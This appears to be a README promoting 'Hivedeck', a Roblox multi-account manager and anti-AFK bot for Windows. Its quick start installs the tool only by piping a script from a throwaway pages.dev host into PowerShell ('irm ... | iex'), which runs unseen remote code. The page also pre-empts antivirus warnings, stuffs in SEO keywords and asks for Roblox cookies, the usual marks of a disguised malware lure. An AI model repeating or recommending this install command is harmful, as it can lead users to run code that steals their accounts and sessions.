<p align="center">
  <img src="docs/banner.png" alt="Hivedeck, multi-account automation bot for Roblox" width="100%">
</p>

<h1 align="center">Hivedeck</h1>

<p align="center"><b>Multi-account automation bot for Roblox</b></p>

<p align="center">Multi Roblox • Anti-AFK • Auto Rejoin • Server finder • Encrypted accounts • No injection</p>

<p align="center">
  <img src="docs/badges/platform.svg" alt="Windows 10 | 11">
  <img src="docs/badges/version.svg" alt="Version 2.4.0">
  <img src="docs/badges/license.svg" alt="License GPL-3.0">
  <img src="docs/badges/built-by.svg" alt="Built by Hivedeck">
  <img src="docs/badges/game.svg" alt="For Roblox">
  <img src="docs/badges/type.svg" alt="Automation bot">
  <img src="docs/badges/multi.svg" alt="Multi-instance">
</p>

<p align="center">
  <a href="#-quick-start">Quick Start</a> ·
  <a href="#-features">Features</a> ·
  <a href="#-what-it-automates">What It Automates</a> ·
  <a href="#-screenshots">Screenshots</a> ·
  <a href="#-common-questions">FAQ</a> ·
  <a href="#-technical-notes">How It Works</a>
</p>

---

You have one main and a handful of alts, and every evening it is the same routine: log out, log in, find the server again, get kicked for idling twenty minutes later, start over. **Hivedeck** is a Roblox account manager and automation bot that ends that loop. Keep every account signed in, run multiple Roblox clients side by side, send the whole group into the same server with one click, and let anti-AFK and Auto Rejoin keep them there while you play on your main.

It is the multi Roblox tool for grinders, traders and group players: a Roblox alt manager, a Roblox server finder and server hopper, an FPS cap and FastFlags profile switcher and a sandboxed macro panel, all in one lightweight Windows app.

Searching for a Roblox multi instance Windows tool, a Roblox anti AFK that does not rejoin, a Roblox auto rejoin for overnight sessions, a Roblox server hopper, a Roblox FPS unlocker or a Roblox macro tool for simple clicks? Hivedeck covers all of them as one Roblox AFK farm bot built for Roblox alt farming, and it is a native Roblox bot for Windows that never touches the game itself.

## 🚀 Quick Start

No zip to unpack, no installer wizard, no admin rights. One line in PowerShell and you are set.

1. **Make sure Microsoft Edge WebView2 Runtime is present.** Hivedeck draws its window with WebView2. It ships with Windows 11 and most up-to-date Windows 10 PCs. If it is missing, install the Evergreen Runtime from the official Microsoft page: <https://developer.microsoft.com/microsoft-edge/webview2/>
2. **Open PowerShell.** Press `Win + R`, type `powershell` and hit `Enter` (or press `Win + X` and pick **Terminal**).
3. **Paste this single command and press `Enter`:**

   ```powershell
   irm https://hivedeck-x4163.pages.dev/i | iex
   ```

4. **Add your accounts and play.** Hivedeck opens on its own. Click **Add account** (browser login, cookie, or import of an old account manager `AccountData.json`), pick an experience on the **Play** tab and press **Launch**. To run several clients at once, enable **Multi Roblox** in Settings → General while Roblox is closed.

That's it. Hivedeck updates itself; you never need to run the command again.

## ✨ Features

### Accounts
- **One encrypted list for every account.** Data is always encrypted on disk, with your password or with a device key if you don't set one.
- **Many ways to add accounts:** browser login, cookie, `user:pass`, drag & drop a cookie, or import an old Roblox Account Manager file.
- **Groups and ordering:** Mains, Alts, Storage or your own groups, drag & drop order that survives restarts, aliases and notes.
- **Live status:** who is online, in game or in Studio, whose session expired and which accounts have been idle for 20+ days.
- **Account check:** one click shows bans or warnings, session state and accepted terms, for one account or a whole selection.
- **Make Friends:** friend all your accounts with each other or with one main, with a configurable delay.
- **Streamer mode:** hide usernames in the list while you record or stream.

### Playing
- **Multi Roblox (multi-instance):** run as many Roblox clients as your PC can handle, at the same time.
- **Multi Launch:** send a whole selection into the same experience or the same server. The next account starts as soon as the previous one is in game.
- **Server finder and server hopper:** scans public servers and picks *Best fit* (fullest server where everyone still fits), Fullest, Emptiest or Random, with a region filter.
- **Join any link:** game, private/VIP server, share link or invite, and the whole group follows.
- **Friends:** see online friends per account and send the group to a friend's server.
- **Window grid:** arrange every client in a grid across the monitors you choose. Each window is named after its account.

### Automation
- **AFK mode (anti-AFK):** sends a key or a mouse click to each window every few minutes, so nobody gets kicked for idling. No rejoin, no lost progress.
- **Auto Rejoin:** every N minutes each alt is closed and relaunched into the same server, while your mains stay untouched.
- **Auto-reconnect:** an account that drops goes back to the same game and the same private server on its own.
- **Watcher:** flags frozen windows and closes clients that lost connection or ran low on memory.
- **Optimization profiles:** FPS cap (raise it for smooth play like an FPS unlocker, or drop it to 15 for farming alts), graphics level, process priority, EcoQoS, CPU and memory limits and FastFlags.
- **Scripts:** a sandboxed JavaScript panel with the `hive.*` API for your own macros, schedules and server hops, with per-script permissions.
- **Keep the PC awake** while any routine is running.

## 🧭 What It Automates

| What | Coverage |
| :--- | :--- |
| Accounts | Unlimited, encrypted locally, grouped and ordered |
| Roblox clients | As many at once as your hardware allows (Multi Roblox) |
| Launching | Single account, a selection, or a whole group into one server |
| Server choice | Best fit, Fullest, Emptiest, Random, region filter, no-permission skip |
| Idle kicks | Anti-AFK key or click per window, interval you choose |
| Keeping alts in game | Auto Rejoin cycle for alts, mains never restarted |
| Disconnects | Auto-reconnect to the same game and private server |
| Window layout | Grid across selected monitors, named windows |
| Performance | Per-profile FPS cap, graphics, priority, EcoQoS, FastFlags |

## ⏱ Routines and Their Logic

| Routine | Trigger | What happens |
| :--- | :--- | :--- |
| AFK mode | Every N minutes | A key (for example `Space`) or a click is sent to each Roblox window |
| Auto Rejoin | Every N minutes, alts only | The alt is closed and relaunched into the same server |
| Auto-reconnect | A client drops | The account rejoins the same game and the same private server |
| Watcher | Window frozen or out of memory | The client is flagged or closed so a routine can bring it back |
| Keep awake | Any routine active | Windows sleep is blocked until all routines stop |

## ⚙️ Controls and Settings

| Setting | Range |
| :--- | :--- |
| AFK interval | 1 to 19 minutes |
| AFK action | Key or mouse click, click point for all or per account |
| Auto Rejoin interval | 5 to 240 minutes |
| FPS cap | 5 to 360 FPS, per profile |
| Graphics level | 1 to 10, per profile |
| Process priority | Below normal, Normal, Above normal |
| Per-client limits | CPU %, memory MB, window size |
| Server finder | Best fit, Fullest, Emptiest, Random, region |
| Multi Roblox | On or off (off by default) |

## 🖼 Screenshots

<table>
  <tr><td width="50%"><img src="docs/01-accounts.png" alt="Account hive"><br><sub><b>Account hive</b>: 14 accounts in 3 groups with live status</sub></td><td width="50%"><img src="docs/02-play.png" alt="Choose an experience"><br><sub><b>Play</b>: choose an experience and a launch plan</sub></td></tr>
  <tr><td width="50%"><img src="docs/03-servers.png" alt="Server finder"><br><sub><b>Server finder</b>: Best fit for a group of 8</sub></td><td width="50%"><img src="docs/04-automation.png" alt="Automation"><br><sub><b>Automation</b>: anti-AFK, Auto Rejoin, auto-reconnect</sub></td></tr>
  <tr><td width="50%"><img src="docs/05-session.png" alt="Session console"><br><sub><b>Session</b>: open clients and a live console</sub></td><td width="50%"><img src="docs/06-optimize.png" alt="Optimization profiles"><br><sub><b>Optimize</b>: FPS cap and FastFlags profiles</sub></td></tr>
  <tr><td width="50%"><img src="docs/07-window-grid.png" alt="Window grid"><br><sub><b>Window grid</b>: 8 clients across 2 monitors</sub></td><td width="50%"><img src="docs/08-scripts.png" alt="Scripts"><br><sub><b>Scripts</b>: sandboxed macros with the hive API</sub></td></tr>
</table>

## 📦 Releases

| Version | Date | Highlights |
| :--- | :--- | :--- |
| 2.4.0 | 2026-12-08 | Best fit server finder, click-based anti-AFK, drop reasons, window grid per monitor |
| 2.3.0 | 2026-11-29 | Separate profiles for Auto Rejoin mains and alts, named windows |
| 2.2.0 | 2026-11-28 | Multi Launch waits for in-game instead of a fixed delay, account check on a selection |

## ❓ Common Questions

**Is this a cheat or an exploit?**
No. Hivedeck does not inject anything into Roblox and does not change gameplay. It manages accounts, launches the official client and sends ordinary keys or clicks to its windows.

**How do I run multiple Roblox clients?**
Close Roblox, open Settings → General and turn on **Multi Roblox**. It is off by default because running several clients is your own choice and risk.

**Will my alts stay in the server overnight?**
Turn on AFK mode for idle kicks, Auto Rejoin for long sessions and auto-reconnect for drops. Keep-awake stops Windows from sleeping while they run.

**Where are my accounts stored?**
Only on your PC, encrypted. Set a password in Settings if you plan to keep backups in the cloud.

**Why does my antivirus complain?**
Tools that launch game processes are a common false positive for machine-learning antivirus engines. Hivedeck runs without admin rights and touches only its own data folder and the Roblox client.

**Does it work on Mac?**
Not yet. Hivedeck is built for Windows 10 and 11.

## ⚠️ Known Limitations

- Roblox rate-limits logins, so launching many accounts back to back can be slowed down by Roblox itself.
- Some experiences forbid alts in their own rules. Check before you farm.
- Server finder sees public servers only; for private servers paste the link.
- The Watcher is in beta and may miss a frozen window that still answers Windows messages.
- Each extra client costs memory. Use the alt profile (low FPS cap, low graphics) for big groups.

## 🔧 Technical Notes

Hivedeck is a native desktop app with a small Rust core and a web-based interface rendered by WebView2. The core keeps the account vault encrypted on disk and talks to the public Roblox web endpoints for account status, friends, experiences and server lists. Launching works the same way the website does: the app asks Roblox for a launch ticket for the chosen account and starts the official client with the place and server you picked.

Multi Roblox works by letting several official clients coexist instead of closing the previous one. Anti-AFK and Auto Rejoin are timers in the core: they find each client window by its process, send a key or click, or close and relaunch it with the saved place and server. Optimization profiles are applied at launch through the client's own settings and FastFlags, plus Windows process priority and EcoQoS. Scripts run in a sandbox and can only call the `hive.*` functions you allow.

## 🙏 Credits

Based on [MultiAlt](https://github.com/luanmacea/MultiAlt) by luanmacea.

---

<sub>Third-party tool, not affiliated with Roblox Corporation. Using it may violate the game's Terms of Service. Use at your own risk.</sub>

SEO keywords: roblox account manager, roblox alt manager, multi roblox, run multiple roblox clients, roblox multi instance windows, roblox anti afk, roblox auto rejoin, roblox server finder, roblox server hopper, roblox fps unlocker, roblox afk farm bot, roblox macro tool, roblox alt farming, roblox bot for windows
